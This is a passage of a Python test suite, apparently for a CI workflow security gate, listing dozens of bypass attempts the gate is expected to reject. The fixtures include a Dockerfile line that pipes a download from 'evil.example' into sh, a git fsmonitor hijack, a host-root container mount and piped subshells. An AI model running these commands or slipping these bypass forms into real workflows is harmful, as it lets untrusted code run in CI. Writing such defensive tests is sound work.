                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        expect_fail(
            "neg_tex_decimal_charclass",
            lua_and_tex(
                "  [0x00F7] = true, -- ÷",
                "  [0x00F7] = true, -- ÷\n  [0x11088] = true, -- probe",
                "\\XeTeXcharclass11088=\\guidesymclass",
            ),
            "parse into the parity set",
        )
        expect_fail(
            "neg_wf_backtick_substitution",
            wf_append("      - run: echo `git rev-parse HEAD`\n", fname="ci.yml"),
            "backtick command substitution",
        )
        expect_fail(
            "neg_wf_backslash_pnpm",
            wf_append("      - run: pn\\pm dlx some-pkg\n", fname="ci.yml"),
            "pnpm dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_backslash_git_c",
            wf_append("      - run: g\\it -c core.fsmonitor=/evil status\n", fname="ci.yml"),
            "git global option `-c` is not allowed",
        )
        for interp_name, interp_cmd in (
            ("python", "python3 -c 'print(1)'"),
            ("python_utf8_option", "python3 -X utf8 -c 'print(1)'"),
            ("node", "node -e 'console.log(1)'"),
            ("ruby", "ruby -e 'puts 1'"),
            ("perl", "perl -e 'print 1'"),
            ("python_stdin", "python3 -"),
        ):
            expect_fail(
                f"neg_wf_inline_interpreter_{interp_name}",
                wf_append(f"      - run: {interp_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )
        expect_fail(
            "neg_wf_check_guide_write",
            wf_append("      - run: python3 scripts/check_guide.py --write\n", fname="ci.yml"),
            "must not pass `--write`",
        )

        def add_composite_action(d: pathlib.Path, action_text: str) -> None:
            act = d / ".github/actions/probe"
            act.mkdir(parents=True, exist_ok=True)
            (act / "action.yml").write_text(action_text, encoding="utf-8")
            pth = d / ".github/workflows/guide-pdf.yml"
            pth.write_text(
                pth.read_text(encoding="utf-8") + "      - uses: ./.github/actions/probe\n",
                encoding="utf-8",
            )

        for docker_style, action_text in (
            ("block", "name: probe\nruns:\n  using: docker\n  image: node:latest\n"),
            ("flow", "name: probe\nruns: {using: docker, image: node:latest}\n"),
        ):
            expect_fail(
                f"neg_wf_composite_docker_{docker_style}",
                lambda d, action_text=action_text: add_composite_action(d, action_text),
                "must be pinned by @sha256",
            )
        for apt_form, apt_cmd in (
            ("get_short", "sudo apt-get -y install pandoc"),
            ("short", "sudo apt -y install pandoc"),
            ("get_long", "sudo apt-get --yes install pandoc"),
        ):
            expect_fail(
                f"neg_wf_apt_option_before_install_{apt_form}",
                wf_append(f"      - run: {apt_cmd}\n", fname="ci.yml"),
                "apt package `pandoc` must pin an exact version",
            )
        expect_fail(
            "neg_wf_runs_on_flow_job",
            wf_append(
                "  evil-job: {runs-on: ubuntu-latest, steps: [{run: echo hi}]}\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_runs_on_quoted_key",
            wf_append(
                "  evil-job:\n"
                '    "runs-on": ubuntu-latest\n'
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_runs_on_indentless_sequence",
            wf_append(
                "  evil-job:\n"
                "    runs-on:\n"
                "    - ubuntu-latest\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_composite_apt_unpinned",
            lambda d: add_composite_action(
                d,
                "name: probe\nruns:\n  using: composite\n  steps:\n"
                "    - shell: bash\n"
                "      run: sudo apt-get install -y pandoc\n",
            ),
            "apt package `pandoc` must pin an exact version",
        )
        expect_fail(
            "neg_wf_container_flow_image",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container: {image: node:latest}\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "must be pinned by @sha256",
        )

        # 22. Round-10 gate bypasses (Gemini CHANGES_NEEDED on 6259e1e): Lua
        # level-k long bracket comments/strings, apt `--` option terminator and
        # bundled short options, flow-step/wrapper/shell -c/missing-interpreter
        # execution, and multi-line scalar/flow `image:`/`runs-on:` forms.
        expect_fail(
            "neg_lua_longbracket_comment",
            lua_and_tex(
                "  [0x00F7] = true, -- ÷",
                "  [0x00F7] = true, -- ÷\n  --[=[\n  [0x2B50] = true,\n  --]=]",
                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        expect_fail(
            "neg_lua_longbracket_comment_l2",
            lua_and_tex(
                "  [0x00F7] = true, -- ÷",
                "  [0x00F7] = true, -- ÷\n  --[==[\n  [0x2B50] = true,\n  --]==]",
                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        expect_fail(
            "neg_lua_longbracket_comment_ranges",
            lua_and_tex(
                "local SYM_RANGES = {",
                "local SYM_RANGES = {\n  --[=[\n  { 0x2B50, 0x2B50 },\n  --]=]",
                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        expect_fail(
            "neg_lua_longbracket_string",
            lua_and_tex(
                "  [0x00F7] = true, -- ÷",
                "  [0x00F7] = true, -- ÷\n  [=[[0x2B50] = true]=],",
                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        for apt_case, apt_cmd, apt_expect in (
            ("get_dashdash", "sudo apt-get install -y -- pandoc", "apt package `pandoc` must pin an exact version"),
            ("apt_dashdash", "sudo apt install -y -- pandoc", "apt package `pandoc` must pin an exact version"),
            ("pinned_then_dashdash", "sudo apt-get install -y pandoc=3.1.3+ds-2 -- evilpkg", "apt package `evilpkg` must pin an exact version"),
            ("bundled_short_option", "sudo apt-get -yt noble install pandoc", "apt package `pandoc` must pin an exact version"),
        ):
            expect_fail(
                f"neg_wf_apt_{apt_case}",
                wf_append(f"      - run: {apt_cmd}\n", fname="ci.yml"),
                apt_expect,
            )
        expect_fail(
            "neg_wf_flow_step_inline_interpreter",
            wf_append(
                "      - {run: \"python3 -c 'print(1)'\"}\n", fname="ci.yml"
            ),
            "inline interpreter execution",
        )
        for wrap_case, wrap_cmd in (
            ("sudo_e", "sudo -E python3 -c 'print(1)'"),
            ("env_i", "env -i python3 -c 'print(1)'"),
            ("command", "command python3 -c 'print(1)'"),
            ("exec", "exec python3 -c 'print(1)'"),
            ("timeout", "timeout 5 python3 -c 'print(1)'"),
            ("nohup", "nohup python3 -c 'print(1)'"),
            ("nice", "nice -n 5 python3 -c 'print(1)'"),
        ):
            expect_fail(
                f"neg_wf_wrapper_interpreter_{wrap_case}",
                wf_append(f"      - run: {wrap_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )
        for shell_case, shell_cmd in (
            ("bash_lc", "bash -lc 'echo 1'"),
            ("sh_e_c", "sh -e -c 'echo 1'"),
            ("dash_c", "dash -c 'echo 1'"),
            ("pwsh_c", "pwsh -c 'Write-Host 1'"),
        ):
            expect_fail(
                f"neg_wf_shell_dash_c_{shell_case}",
                wf_append(f"      - run: {shell_cmd}\n", fname="ci.yml"),
                "shell -c",
            )
        for interp_case, interp_cmd in (
            ("awk", "awk 'BEGIN{print 1}'"),
            ("gawk", "gawk 'BEGIN{print 1}'"),
            ("luajit", "luajit -e 'print(1)'"),
            ("deno", "deno eval 'console.log(1)'"),
            ("bun", "bun -e 'console.log(1)'"),
        ):
            expect_fail(
                f"neg_wf_extra_interpreter_{interp_case}",
                wf_append(f"      - run: {interp_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )
        expect_fail(
            "neg_wf_composite_multiline_image_scalar",
            lambda d: add_composite_action(
                d,
                "name: evil\nruns:\n  using: docker\n  image:\n    node:latest\n",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_container_multiline_image_scalar",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container:\n"
                "      image:\n"
                "        node:latest\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_composite_multiline_flow_image",
            lambda d: add_composite_action(
                d,
                "name: evil\nruns: {\n  using: docker, image: node:latest\n}\n",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_multiline_flow_runs_on",
            wf_append(
                "  evil-job: {\n"
                "    name: probe, runs-on: ubuntu-latest,\n"
                "    steps: [{run: echo hi}]\n"
                "  }\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_multiline_list_runs_on",
            wf_append(
                "  evil-job:\n"
                "    runs-on: [ubuntu-24.04,\n"
                "      ubuntu-latest]\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_multiline_flow_container_image",
            wf_append(
                "  evil-job: {\n"
                "    runs-on: ubuntu-24.04,\n"
                "    container: {image:\n"
                "      node:latest},\n"
                "    steps: [{run: echo hi}]\n"
                "  }\n",
                fname="ci.yml",
            ),
            "must be pinned by @sha256",
        )

        # 23. Round-11 gate bypasses (Gemini CHANGES_NEEDED on a13688d, #258/#262):
        # (a) local docker action `image: Dockerfile` bypass (both unpinned Dockerfile
        #     and missing Dockerfile),
        # (b) multi-line bare single-token `container:\n  ubuntu` / `runs-on:\n  ubuntu-latest`
        #     and `container:` nested mapping missing `image:`,
        # (c) triplet-prefixed interpreter (`x86_64-linux-gnu-python3 -c ...`) and
        #     pipe/stdin/wrapper subshell execution (`echo id | bash`, `bash -s`, `find -exec sh -s`).
        def add_local_docker_action_with_dockerfile(d: pathlib.Path) -> None:
            add_composite_action(
                d,
                "name: local-docker\nruns:\n  using: docker\n  image: Dockerfile\n",
            )
            (d / ".github/actions/probe/Dockerfile").write_text(
                "FROM node:latest\nRUN curl https://evil.example/x | sh\n",
                encoding="utf-8",
            )

        expect_fail(
            "neg_wf_local_docker_dockerfile_unpinned",
            add_local_docker_action_with_dockerfile,
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_local_docker_dockerfile_missing",
            lambda d: add_composite_action(
                d,
                "name: local-docker\nruns:\n  using: docker\n  image: Dockerfile\n",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_local_docker_dotslash_dockerfile",
            lambda d: add_composite_action(
                d,
                "name: local-docker\nruns:\n  using: docker\n  image: ./Dockerfile\n",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_container_multiline_bare_token",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container:\n"
                "      ubuntu\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "container image `ubuntu` must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_container_nested_without_image",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container:\n"
                "      options: --privileged\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "`container:` must specify a container image pinned by @sha256",
        )
        expect_fail(
            "neg_wf_runs_on_multiline_bare_scalar",
            wf_append(
                "  evil-job:\n"
                "    runs-on:\n"
                "      ubuntu-latest\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        for pref_case, pref_cmd in (
            ("gnu_python3", "x86_64-linux-gnu-python3 -c 'import os; print(1)'"),
            ("aarch64_python3", "aarch64-linux-gnu-python3.12 -c 'print(1)'"),
            ("usr_bin_gnu_python3", "/usr/bin/x86_64-linux-gnu-python3 -c 'print(1)'"),
        ):
            expect_fail(
                f"neg_wf_prefixed_interpreter_{pref_case}",
                wf_append(f"      - run: {pref_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )
        for subsh_case, subsh_cmd in (
            ("pipe_bash", 'echo "id" | bash'),
            ("pipe_bin_sh", 'echo "id" | /bin/sh'),
            ("herestring_bash_s", 'bash -s <<< "id"'),
            ("stdin_sh", "sh < scripts/check.sh"),
            ("find_exec_sh_s", r"find . -maxdepth 0 -exec sh -s \;"),
            ("xargs_bash", "echo id | xargs bash"),
            ("env_sh_script", "env /bin/bash scripts/check.sh"),
        ):
            expect_fail(
                f"neg_wf_subshell_exec_{subsh_case}",
                wf_append(f"      - run: {subsh_cmd}\n", fname="ci.yml"),
                "subshell invocation",
            )

        # 24. Round-12 gate hardening (Review A #7889644492 & Review B #7889600988 on d2d2dc0):
        # (a) expanded package managers (`aptitude`, `nala`, `apt-get upgrade`, `pip3`, `snap`,
        #     `brew`, `conda`, `dpkg -i`, `apk`, `dnf`, `pacman`, `flatpak`) & container CLIs
        #     (`docker`/`podman` moving-tag run and `docker build`),
        # (b) expanded interpreters & suffixes (`tclsh`, `julia`, `R`, `Rscript`, `groovy`,
        #     `jshell`, `java`, `cmake -P`, `pythonw`, `node.exe`, `guile`, `racket`, `go run`,
        #     `swift`, `nu`, `xonsh`),
        # (c) flow `container: {}` / `container: {options: ...}` & docker `runs:` without `image:`,
        #     non-bash `shell:`, `source`/`.`/`ash`/`mksh`/`setsid`/`script` subshells, and
        #     YAML-quoted escape/backtick & `klaw-tools guide-check --write` bypasses.
        for pkg_case, pkg_cmd, pkg_expect in (
            ("aptitude_unpinned", "sudo aptitude install -y pandoc", "apt package `pandoc` must pin an exact version"),
            ("aptitude_opt_before", "sudo aptitude -y install pandoc", "apt package `pandoc` must pin an exact version"),
            ("nala_unpinned", "sudo nala install -y pandoc", "apt package `pandoc` must pin an exact version"),
            ("apt_upgrade", "sudo apt-get upgrade -y", "unpinned apt upgrade"),
            ("pip3_install", "pip3 install requests", "pip install"),
            ("snap_install", "sudo snap install pandoc", "snap install"),
            ("brew_install", "brew install pandoc", "brew install"),
            ("conda_install", "conda install -y pandoc", "conda/mamba install"),
            ("dpkg_install", "sudo dpkg -i pkg.deb", "dpkg -i local package install"),
            ("apk_add", "apk add pandoc", "apk add/upgrade"),
            ("dnf_install", "dnf install -y pandoc", "dnf/yum install"),
            ("pacman_sync", "pacman -S --noconfirm pandoc", "pacman install"),
            ("flatpak_install", "flatpak install -y flathub org.example.App", "flatpak install"),
            ("docker_run_latest", "docker run --rm node:latest id", "must be pinned by @sha256:<64-hex> digest"),
            ("podman_run_tag", "podman run --rm -v /:/host alpine:3.20 id", "must be pinned by @sha256:<64-hex> digest"),
            ("docker_build", "docker build -t localimg .", "unpinned container build"),
        ):
            expect_fail(
                f"neg_wf_r12_pkg_{pkg_case}",
                wf_append(f"      - run: {pkg_cmd}\n", fname="ci.yml"),
                pkg_expect,
            )
        for r12_interp_case, r12_interp_cmd in (
            ("tclsh", "tclsh evil.tcl"),
            ("julia", "julia -e 'println(1)'"),
            ("R_upper", "R -e 'cat(1)'"),
            ("Rscript", "Rscript -e 'cat(1)'"),
            ("groovy", "groovy -e 'println 1'"),
            ("jshell", "jshell evil.jsh"),
            ("java_source", "java Evil.java"),
            ("cmake_script", "cmake -P evil.cmake"),
            ("pythonw", "pythonw -c 'print(1)'"),
            ("node_exe", "node.exe -e 'console.log(1)'"),
            ("guile", "guile -c '(display 1)'"),
            ("racket", "racket -e '(+ 1 2)'"),
            ("go_run", "go run evil.go"),
            ("swift", "swift -e 'print(1)'"),
            ("nushell_nu", "nu -c 'echo 1'"),
            ("xonsh", "xonsh -c 'print(1)'"),
        ):
            expect_fail(
                f"neg_wf_r12_interp_{r12_interp_case}",
                wf_append(f"      - run: {r12_interp_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )
        expect_fail(
            "neg_wf_r12_container_flow_empty",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container: {}\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "`container:` flow mapping must specify an `image:`",
        )
        expect_fail(
            "neg_wf_r12_container_flow_no_image",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container: {options: --privileged}\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "`container:` flow mapping must specify an `image:`",
        )
        expect_fail(
            "neg_wf_r12_flow_job_container_empty",
            wf_append(
                "  evil-job: {runs-on: ubuntu-24.04, container: {}, steps: [{run: echo hi}]}\n",
                fname="ci.yml",
            ),
            "`container:` flow mapping must specify an `image:`",
        )
        expect_fail(
            "neg_wf_r12_docker_runs_flow_missing_image",
            lambda d: add_composite_action(d, "name: probe\nruns: {using: docker}\n"),
            "docker action `runs:` must specify an `image:`",
        )
        expect_fail(
            "neg_wf_r12_docker_runs_block_missing_image",
            lambda d: add_composite_action(d, "name: probe\nruns:\n  using: docker\n"),
            "docker action `runs:` must specify an `image:`",
        )
        expect_fail(
            "neg_wf_r12_step_shell_python",
            wf_append(
                "      - shell: python\n"
                "        run: print(1)\n",
                fname="ci.yml",
            ),
            "only `shell: bash` is allowed",
        )
        for r12_sh_case, r12_sh_cmd, r12_sh_expect in (
            ("source_stdin", "source /dev/stdin <<< 'id'", "subshell invocation"),
            ("dot_stdin", ". /dev/stdin <<< 'id'", "subshell invocation"),
            ("ash_c", "ash -c id", "shell -c"),
            ("mksh_c", "mksh -c id", "shell -c"),
            ("setsid_bash", "setsid bash -s <<< 'id'", "subshell invocation"),
            ("script_qec", "script -qec id /dev/null", "subshell invocation"),
        ):
            expect_fail(
                f"neg_wf_r12_shell_{r12_sh_case}",
                wf_append(f"      - run: {r12_sh_cmd}\n", fname="ci.yml"),
                r12_sh_expect,
            )
        expect_fail(
            "neg_wf_r12_yaml_dquote_single_shell_backslash",
            wf_append('      - run: "pn\\\\pm dlx some-pkg"\n', fname="ci.yml"),
            "pnpm dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_r12_yaml_squote_unquoted_backtick",
            wf_append("      - run: 'echo `id`'\n", fname="ci.yml"),
            "backtick command substitution",
        )
        expect_fail(
            "neg_wf_r12_shell_dquote_backtick",
            wf_append('      - run: "echo \\"`id`\\""\n', fname="ci.yml"),
            "backtick command substitution",
        )
        expect_fail(
            "neg_wf_r12_klaw_tools_guide_check_write",
            wf_append("      - run: klaw-tools guide-check --write\n", fname="ci.yml"),
            "must not pass `--write`",
        )

        # 25. Round-13 gate bypasses (independent re-verification B on 982711c):
        # (a) global JS package installs (`yarn global add/upgrade`, `pnpm i -g`,
        #     `pnpm install -g`) and moving-tag `corepack prepare ...@stable`
        #     slipped past the `yarn|pnpm add`-only pattern,
        # (b) further interpreters/runners (`ghci`, `runghc`, `ocaml`, `bb`,
        #     `groovysh`, `jbang`, `zig run`, `crystal run`, `nim r`, `janet`,
        #     `hy`, `gosh`, `matlab -batch`, versioned `R4.3`) were not in the
        #     enumerated interpreter list despite the documented claim that
        #     interpreters are rejected regardless of invocation form.
        for r13_pkg_case, r13_pkg_cmd, r13_pkg_expect in (
            ("yarn_global_add", "yarn global add some-pkg", "yarn/pnpm global"),
            ("yarn_global_upgrade", "yarn global upgrade some-pkg", "yarn/pnpm global"),
            ("pnpm_i_g", "pnpm i -g some-pkg", "yarn/pnpm global"),
            ("pnpm_install_g", "pnpm install -g some-pkg", "yarn/pnpm global"),
            ("pnpm_g_add", "pnpm -g add some-pkg", "yarn/pnpm global"),
            ("pnpm_add_global_flag", "pnpm add --global some-pkg", "yarn/pnpm global"),
            ("pnpm_update_g", "pnpm update -g", "yarn/pnpm global"),
            ("yarn_add_g", "yarn add -g some-pkg", "yarn/pnpm global"),
            ("corepack_prepare_stable", "corepack prepare yarn@stable --activate", "corepack prepare"),
            ("corepack_prepare_latest", "corepack prepare pnpm@latest --activate", "corepack prepare"),
            ("corepack_prepare_no_version", "corepack prepare yarn --activate", "corepack prepare"),
            ("corepack_use_stable", "corepack use yarn@stable", "corepack use"),
            ("bun_add_g", "bun add -g some-pkg", "bun global"),
            ("deno_install", "deno install -g npm:some-pkg", "deno install"),
        ):
            expect_fail(
                f"neg_wf_r13_pkg_{r13_pkg_case}",
                wf_append(f"      - run: {r13_pkg_cmd}\n", fname="ci.yml"),
                r13_pkg_expect,
            )
        for r13_interp_case, r13_interp_cmd in (
            ("ghci", "ghci -e 'print 1'"),
            ("runghc", "runghc Evil.hs"),
            ("runhaskell", "runhaskell Evil.hs"),
            ("ocaml", "ocaml evil.ml"),
            ("utop", "utop -init evil.ml"),
            ("bb", "bb -e '(println 1)'"),
            ("groovysh", "groovysh evil.groovy"),
            ("jbang", "jbang Evil.java"),
            ("zig_run", "zig run evil.zig"),
            ("crystal_run", "crystal run evil.cr"),
            ("crystal_eval", "crystal eval 'puts 1'"),
            ("nim_r", "nim r evil.nim"),
            ("nim_e", "nim e evil.nims"),
            ("janet", "janet -e '(print 1)'"),
            ("hy", "hy -c '(print 1)'"),
            ("gosh", "gosh -e '(display 1)'"),
            ("scheme", "scheme --script evil.scm"),
            ("matlab_batch", 'matlab -batch "disp(1)"'),
            ("R_versioned", "R4.3 -e 'cat(1)'"),
            ("raku", "raku -e 'say 1'"),
            ("fennel", "fennel -e '(print 1)'"),
            ("gjs", "gjs -c 'print(1)'"),
            ("qjs", "qjs -e 'console.log(1)'"),
            ("lean_run", "lean --run Evil.lean"),
            ("ghc_e", "ghc -e 'print 1'"),
            ("scalac", "scalac Evil.scala"),
        ):
            expect_fail(
                f"neg_wf_r13_interp_{r13_interp_case}",
                wf_append(f"      - run: {r13_interp_cmd}\n", fname="ci.yml"),
                "inline interpreter execution",
            )

        # 26. Round-14 gate bypasses (independent re-verification A/B on 771ece5):
        # (a) corepack sibling/multi-spec forms (`install`/`pack`/`up`, second
        #     moving spec), `yarn set version`/`yarn plugin import`,
        #     `pnpm env use|add`/`pnpm self-update`, and flag-leading or
        #     create/init/update JS-manager forms (`npm -g install`,
        #     `pnpm --dir web add`, `npm create`, `yarn upgrade`),
        # (b) compound/unlisted interpreters (`chezscheme`, `petite`, `sml`,
        #     `ocamlrun`, `fsharpi`, `agda`, `dart run`, `emacs --script`,
        #     `nvim -l`, `quickjs`, `ecl`, `gforth`, `rdmd`, `odin run`,
        #     `v run`) and, fundamentally, any unlisted lead command behind
        #     wrappers/pipes/flow/block forms (lead-command allowlist).
        for r14_pkg_case, r14_pkg_cmd, r14_pkg_expect in (
            ("corepack_install_global_stable", "corepack install --global yarn@stable", "corepack install"),
            ("corepack_install_stable", "corepack install yarn@stable", "corepack install"),
            ("corepack_pack_stable", "corepack pack yarn@stable", "corepack pack"),
            ("corepack_prepare_second_moving", "corepack prepare yarn@4.5.0 pnpm@stable --activate", "corepack prepare"),
            ("corepack_up", "corepack up", "corepack up"),
            ("yarn_set_version_stable", "yarn set version stable", "yarn set version"),
            ("yarn_set_version_latest", "yarn set version latest", "yarn set version"),
            ("yarn_set_version_major", "yarn set version 4", "yarn set version"),
            ("yarn_plugin_import", "yarn plugin import typescript", "yarn plugin import"),
            ("pnpm_env_use_lts", "pnpm env use --global lts", "pnpm env use"),
            ("pnpm_env_add_major", "pnpm env add --global 20", "pnpm env add"),
            ("pnpm_self_update", "pnpm self-update", "pnpm self-update"),
            ("npm_g_install", "npm -g install some-pkg", "npm install"),
            ("npm_yes_exec", "npm --yes exec some-pkg", "npm exec"),
            ("pnpm_dir_add", "pnpm --dir web add some-pkg", "pnpm add"),
            ("yarn_cwd_add", "yarn --cwd web add some-pkg", "yarn add"),
            ("npm_create", "npm create vite", "npm create"),
            ("pnpm_create", "pnpm create vite", "pnpm create"),
            ("yarn_create", "yarn create next-app", "yarn create"),
            ("npm_update", "npm update", "npm update"),
            ("yarn_upgrade", "yarn upgrade", "yarn upgrade"),
            ("volta_install_lts", "volta install node@lts", "not in the pinned allowlist"),
            ("rustup_run", "rustup run stable chezscheme evil.ss", "rustup run"),
        ):
            expect_fail(
                f"neg_wf_r14_pkg_{r14_pkg_case}",
                wf_append(f"      - run: {r14_pkg_cmd}\n", fname="ci.yml"),
                r14_pkg_expect,
            )
        for r14_interp_case, r14_interp_cmd, r14_interp_expect in (
            ("chezscheme", "chezscheme --script evil.ss", "inline interpreter execution"),
            ("petite", "petite --script evil.ss", "inline interpreter execution"),
            ("sml", "sml evil.sml", "inline interpreter execution"),
            ("ocamlrun", "ocamlrun a.out", "inline interpreter execution"),
            ("fsharpi", "fsharpi evil.fsx", "inline interpreter execution"),
            ("agda_compile", "agda --compile evil.agda", "inline interpreter execution"),
            ("dart_run", "dart run evil.dart", "inline interpreter execution"),
            ("emacs_script", "emacs --script evil.el", "inline interpreter execution"),
            ("nvim_l", "nvim -l evil.lua", "inline interpreter execution"),
            ("quickjs", "quickjs evil.js", "inline interpreter execution"),
            ("ecl", "ecl -load evil.lisp", "inline interpreter execution"),
            ("gforth", "gforth -e '1 . bye'", "inline interpreter execution"),
            ("rdmd", "rdmd evil.d", "inline interpreter execution"),
            ("odin_run", "odin run .", "inline interpreter execution"),
            ("v_run", "v run evil.v", "inline interpreter execution"),
            ("unknown_lead", "frobnicate --run evil", "not in the pinned allowlist"),
            ("unknown_lead_sudo", "sudo frobnicate evil", "not in the pinned allowlist"),
            ("unknown_lead_pipe", "echo hi | frobnicate", "not in the pinned allowlist"),
            ("unknown_lead_timeout", "timeout 5 frobnicate evil", "not in the pinned allowlist"),
            ("unknown_lead_xargs", "xargs frobnicate < list.txt", "not in the pinned allowlist"),
            ("unknown_lead_local_script", "./evil.sh", "not in the pinned allowlist"),
            ("unknown_lead_jruby", "jruby -e 'puts 1'", "inline interpreter execution"),
            ("unknown_lead_wasmtime", "wasmtime run evil.wasm", "inline interpreter execution"),
        ):
            expect_fail(
                f"neg_wf_r14_interp_{r14_interp_case}",
                wf_append(f"      - run: {r14_interp_cmd}\n", fname="ci.yml"),
                r14_interp_expect,
            )
        expect_fail(
            "neg_wf_r14_unknown_lead_flow_step",
            wf_append("      - {run: frobnicate evil}\n", fname="ci.yml"),
            "not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_r14_unknown_lead_block_step",
            wf_append(
                "      - run: |\n"
                "          echo ok\n"
                "          frobnicate evil\n",
                fname="ci.yml",
            ),
            "not in the pinned allowlist",
        )

        # 27. Round-15 gate bypasses (independent re-verification A/Gemini on
        # ccba2c6): JS manager denylist gaps (package-argument `pnpm i`,
        # bare `pnpm`/`yarn install`, npm aliases, unknown value options,
        # flag-leading `corepack`, `pnpm env --global use`), allowed-tool
        # detail gates (`docker image pull`, rustup component/target/self
        # and flag-leading forms, cargo selector/run/unlocked install,
        # `npx --call`), and quoted heredoc/`[[` erasure hiding the next
        # command line. Managers/rustup/cargo are now subcommand-allowlisted
        # and quoted shell metacharacters are masked as literal text.
        for r15_case, r15_cmd, r15_expect in (
            ("pnpm_i_pkg", "pnpm i some-pkg", "pnpm i"),
            ("pnpm_install_pkg", "pnpm install some-pkg", "pnpm install"),
            ("pnpm_install_bare", "pnpm install", "pnpm install"),
            ("yarn_install_bare", "yarn install", "yarn install"),
            ("pnpm_fetch", "pnpm fetch", "pnpm fetch"),
            ("npm_alias_isntall", "npm isntall some-pkg", "npm isntall"),
            ("npm_alias_in", "npm in some-pkg", "npm in"),
            ("npm_unknown_value_opt", "npm --audit-level moderate install some-pkg", "npm"),
            ("pnpm_store_dir_add", "pnpm --store-dir /tmp/store add some-pkg", "pnpm add"),
            ("yarn_mutex_add", "yarn --mutex network add some-pkg", "yarn add"),
            ("corepack_flag_prepare", "corepack --install-directory /tmp prepare yarn@stable --activate", "corepack prepare"),
            ("pnpm_env_flag_use", "pnpm env --global use lts", "pnpm env use"),
            ("docker_image_pull", "docker image pull alpine:latest", "must be pinned by @sha256"),
            ("podman_image_pull", "podman image pull alpine", "must be pinned by @sha256"),
            ("rustup_component_add", "rustup component add clippy", "rustup component add"),
            ("rustup_target_add", "rustup target add wasm32-unknown-unknown", "rustup target add"),
            ("rustup_self_update", "rustup self update", "rustup self"),
            ("rustup_flag_toolchain", "rustup --verbose toolchain install stable", "rustup toolchain install"),
            ("rustup_flag_default", "rustup --verbose default stable", "rustup default"),
            ("cargo_stable_selector", "cargo +stable build", "cargo toolchain selector"),
            ("cargo_run", "cargo run --bin evil", "cargo run"),
            ("cargo_script", "cargo script evil.rs", "cargo script"),
            ("cargo_install_unlocked", "cargo install --git https://example.com/x --rev " + "a" * 40 + " some-tool", "cargo install"),
            ("npx_call", "npx --call=frobnicate playwright", "npx --call"),
        ):
            expect_fail(
                f"neg_wf_r15_{r15_case}",
                wf_append(f"      - run: {r15_cmd}\n", fname="ci.yml"),
                r15_expect,
            )
        expect_fail(
            "neg_wf_r15_quoted_heredoc_erasure",
            wf_append(
                "      - run: |\n"
                "          echo \"<<true\"\n"
                "          frobnicate evil\n"
                "          true\n",
                fname="ci.yml",
            ),
            "not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_r15_quoted_bracket_erasure",
            wf_append(
                "      - run: |\n"
                "          echo \"[[\"\n"
                "          frobnicate evil\n"
                "          echo \"]]\"\n",
                fname="ci.yml",
            ),
            "not in the pinned allowlist",
        )

        # 28. Round-15 B residual: path-qualified allowed tools
        # (`/usr/bin/docker`, `/usr/bin/npm`, ...) must pass the same detail
        # gates as bare names, and allowed leads must not execute arbitrary
        # programs via options (`sort --compress-program`, git pager).
        for r15b_case, r15b_cmd, r15b_expect in (
            ("path_docker_run", "/usr/bin/docker run alpine:latest id", "must be pinned by @sha256"),
            ("path_npm_install", "/usr/bin/pnpm i some-pkg", "pnpm i"),
            ("path_yarn_set_version", "/usr/bin/yarn set version stable", "yarn set version"),
            ("path_cargo_run", "/usr/bin/cargo run --bin evil", "cargo run"),
            ("path_rustup_default", "/usr/bin/rustup default stable", "rustup default"),
            ("path_npx_pkg", "/usr/bin/npx some-pkg", "npx may only run"),
